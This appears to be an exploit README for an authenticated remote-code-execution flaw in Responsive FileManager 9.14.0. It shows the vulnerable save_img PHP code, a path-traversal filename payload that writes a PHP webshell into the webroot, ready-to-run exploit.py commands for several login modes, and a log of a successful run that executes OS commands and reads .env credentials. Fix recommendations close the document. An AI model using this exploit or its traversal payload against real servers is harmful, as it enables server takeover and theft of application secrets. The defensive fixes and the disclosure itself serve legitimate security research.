# Responsive FileManager <= 9.14.0 — Authenticated RCE via `save_img` Path Traversal + Arbitrary File Write

🔥 **Vulnerability Summary**

The open-source file manager **Responsive FileManager** versions **<= 9.14.0** is vulnerable to an **authenticated Remote Code Execution** vulnerability. This critical flaw allows **any authenticated user** with FileManager access to upload arbitrary PHP files to the web server's document root — resulting in full server compromise.

The vulnerability resides in the `save_img` action of `ajax_calls.php`. This function is designed for the TUI Image Editor to save edited images, but it accepts the output filename (`$_POST['name']`) **without any extension validation or path traversal filtering**. The base64-decoded content is written directly via `file_put_contents()` without verifying it is actually a valid image.

**Breakthrough Discovery:** While the `$_POST['path']` parameter is validated by `checkRelativePath()` to prevent directory traversal, `$_POST['name']` has **zero validation**. An attacker can inject `../../../../../../public/shell.php` as the filename, causing `file_put_contents()` to resolve the path traversal and write a PHP webshell directly into the webroot. Combined with a PHP `disable_functions` bypass (e.g. mm0r1 UAF exploit), this achieves **full OS command execution** even on hardened servers.

> **Note:** CVE-2020-10567 originally reported the missing extension validation in `save_img`. However, the path traversal via `$_POST['name']` to achieve webroot write was never documented. Additionally, many applications (such as **Acelle Email Marketing**) still ship with the **unpatched 9.14.0 release** — making this vulnerability actively exploitable in the wild. The master branch added an extension whitelist + `getimagesize()` check, but introduced a new **TOCTOU race condition** (file is written to disk before validation, then deleted if invalid).

🔍 **Affected Software**

- **Software:** Responsive FileManager
- **Affected Version:** <= 9.14.0
- **Vulnerability Type:** Authenticated RCE via Arbitrary File Write + Path Traversal
- **CVSS Score:** 9.1 (Critical)
- **CWE:** CWE-434 (Unrestricted Upload of File with Dangerous Type), CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Impact:** Full Server Compromise — Remote Code Execution

**Known Affected Applications:**
| Application | Version | FileManager Path | Status |
| --- | --- | --- | --- |
| Acelle Email Marketing | <= 4.0.26 | `/filemanager2/` | ✅ Confirmed RCE |
| Standalone RFM (from GitHub) | <= 9.14.0 | `/filemanager/` | ✅ Vulnerable |
| Any CMS/app bundling RFM 9.14.0 | varies | varies | ✅ Vulnerable |

🧨 **What Attackers Can Do**

| Capability | Impact |
| --- | --- |
| 🐚 Write PHP webshell to webroot | **Remote Code Execution** |
| 📖 Read `/etc/passwd`, `.env`, database configs | **Sensitive Data Exposure** |
| 🔑 Extract `APP_KEY`, `DB_PASSWORD`, SMTP credentials | **Full Application Takeover** |
| 💻 Execute OS commands (with `disable_functions` bypass) | **Full Server Compromise** |
| 📂 List and read any file on the filesystem | **Information Disclosure** |
| 🔧 Modify application files and configs | **Persistent Backdoor** |

🧪 **Exploit Features**

- 🔐 **Supports multiple auth methods** — Acelle login, cookie auth, access key (`akey`), or no-auth standalone
- 📁 **Auto-detects traversal depth** — tries multiple `../../` depths to find the webroot
- 🐚 **Accepts any PHP shell** — designed to work with `disable_functions` bypass shells (cmd7.php for PHP 7.x-8.1, cmd83.php for PHP 8.2+)
- 📍 **Auto-detects FileManager path** — handles `/filemanager/`, `/filemanager2/`, custom paths
- 🎯 **Auto-verifies RCE** — runs `id`, `whoami`, `uname -a` after upload to confirm execution
- 🎲 **Random filename generation** — stealth by default

🧠 **Vulnerable Code**

```php
// ajax_calls.php — save_img action (Acelle/RFM 9.14.0)

case 'save_img':
    $info = pathinfo($_POST['name']);        // ← No validation on 'name'!
    $image_data = $_POST['url'];

    if (preg_match('/^data:image\/(\w+);base64,/', $image_data, $type)) {
        $image_data = substr($image_data, strpos($image_data, ',') + 1);
        $type = strtolower($type[1]);        // ← Extracted type NEVER used for filename
        $image_data = base64_decode($image_data);
    }

    // VULNERABILITY: Three critical flaws combined
    // 1. $_POST['name'] has NO extension validation (can be .php)
    // 2. $_POST['name'] has NO path traversal check (can contain ../../)
    // 3. $image_data is NOT validated as an actual image

    file_put_contents(
        $config['current_path'] . $_POST['path'] . $_POST['name'],
        $image_data                          // ← Arbitrary content written to arbitrary path!
    );
```

**Contrast with `$_POST['path']` which IS validated:**
```php
// ajax_calls.php line 28 — path IS checked
if(isset($_POST['path']) && !checkRelativePath($_POST['path'])) {
    response(trans('wrong path').AddErrorLocation())->send();
    exit;
}

// But $_POST['name'] — NEVER checked for traversal or extension!
```

**Path resolution example:**
```
current_path = ../../storage/app/users/{uid}/home/files/
$_POST['path'] = /
$_POST['name'] = ../../../../../../public/shell.php

Result: ../../storage/app/users/{uid}/home/files/../../../../../../public/shell.php
      = public/shell.php (in webroot!)
```

🚀 **Usage**

### Acelle Email Marketing

```bash
python3 exploit.py -t http://target.com -s cmd7.php --acelle -e user@mail.com -p password123
```

### Standalone FileManager (no auth required)

```bash
python3 exploit.py -t http://target.com/filemanager -s cmd7.php
```

### With Access Key

```bash
python3 exploit.py -t http://target.com/filemanager -s cmd7.php -k myAccessKey
```

### Cookie Authentication (from browser)

```bash
python3 exploit.py -t http://target.com/filemanager -s cmd7.php -c "PHPSESSID=abc123"
```

### Custom Options

```bash
python3 exploit.py -t http://target.com -s cmd83.php --fm-path /assets/filemanager --depth 10 -o backdoor.php
```

### Options

| Flag | Description |
| --- | --- |
| `-t, --target` | Target URL (app root or FileManager URL) |
| `-s, --shell` | Local PHP shell file to upload (e.g. `cmd7.php`, `cmd83.php`) |
| `--fm-path` | Path to FileManager from app root (e.g. `/filemanager`) |
| `-k, --akey` | FileManager access key (if `USE_ACCESS_KEYS` is enabled) |
| `--depth` | Max path traversal depth (default: 6) |
| `--acelle` | Acelle Email Marketing mode (login via `/login`) |
| `-e, --email` | Login email (for `--acelle` mode) |
| `-p, --password` | Login password (for `--acelle` mode) |
| `-c, --cookie` | Cookie string for pre-authenticated session |
| `-o, --output` | Remote filename for the shell (default: random) |
| `--verify-cmd` | Command to verify RCE (default: `id`) |

📸 **Confirmed Exploitation (Acelle Email v4.0.26)**

```
$ python3 exploit.py -t http://localhost.yucaerin -s cmd7.php --acelle -e user@mail.com -p pass123

[+] Login successful!
[+] FileManager session initialized
[*] Trying: ../../../../../../public/yuca_raxdpw.php
[+] Shell uploaded to webroot!

[*] $ id
    uid=152811(xxx) gid=10000(xxx) groups=10000(xxx)
[+] Command execution CONFIRMED!

[*] $ whoami
    xxx

[*] $ uname -a
    Linux LAPTOP-LDHL0L6V 6.18.33.2-microsoft-standard-WSL2 #1 SMP PREEMPT_DYNAMIC Thu Jun 18 21:54:43 UTC 2026 x86_64 x86_64 x86_64 GNU/Linux

Shell: http://localhost.yucaerin/yuca_raxdpw.php?cmd=<command>
```

**Sensitive data accessed via shell:**
```
APP_KEY=base64:QmcFxcj2pCZEOUgFIH6KkktDUTqfWuMVZ2dM/2xxeoo=
DB_HOST=localhost.yucaerin
DB_DATABASE=yucaerin_marketing
DB_USERNAME=yucaerin_user_marketing
DB_PASSWORD=**REDACTED**
MAIL_HOST=mail.localhost.yucaerin
MAIL_PASSWORD=**REDACTED**
```

🛠 **Fix Recommendations**

```php
// SECURE: Validate extension AND sanitize path traversal in $_POST['name']
case 'save_img':
    $info = pathinfo($_POST['name']);
    $ext = strtolower($info['extension']);

    // 1. Whitelist image extensions ONLY
    $allowed = array('gif', 'jpg', 'jpeg', 'png', 'webp');
    if (!in_array($ext, $allowed, true)) {
        response('Extension not allowed')->send();
        exit;
    }

    // 2. Strip ALL path separators from filename
    $safe_name = basename($_POST['name']);  // Remove any directory components
    if ($safe_name !== $_POST['name']) {
        response('Invalid filename')->send();
        exit;
    }

    // 3. Apply fix_filename() sanitization
    $safe_name = fix_filename($safe_name, $config);

    // 4. Validate decoded content is actually an image
    $image_data = base64_decode(...);
    $tmp = tempnam(sys_get_temp_dir(), 'rfm');
    file_put_contents($tmp, $image_data);
    if (@getimagesize($tmp) === false) {
        unlink($tmp);
        response('Invalid image data')->send();
        exit;
    }

    // 5. Move validated file to destination
    rename($tmp, $config['current_path'] . $_POST['path'] . $safe_name);
```

**Additional hardening:**
- Apply `checkRelativePath()` to `$_POST['name']` (not just `$_POST['path']`)
- Use `basename()` on all user-supplied filenames before filesystem operations
- Implement Content Security Policy headers for the FileManager interface
- Remove empty string `''` from `editable_text_file_exts` and `ext_file` arrays
- Add `getimagesize()` validation BEFORE writing to disk (not after — avoid TOCTOU)

🧠 **Researcher**

- Credit: [Yucaerin](https://yucaerin.github.io)

📚 **References**

- [Responsive FileManager GitHub (Archived)](https://github.com/trippo/ResponsiveFilemanager)
- [CVE-2020-10567 — Original save_img report (extension only)](https://www.cvedetails.com/cve/CVE-2020-10567/)
- [GitHub Issue #600 — Original disclosure](https://github.com/trippo/ResponsiveFilemanager/issues/600)
- [Acelle Email Marketing](https://acellesend.com/)
- [Acelle Product](https://codecanyon.net/item/acelle-email-marketing-web-application/17796082)

🔒 **Disclaimer:**

This information is provided for **educational** and **authorized penetration testing** purposes only. Unauthorized exploitation of computer systems is illegal and unethical. Always obtain explicit written permission before testing any target you do not own.
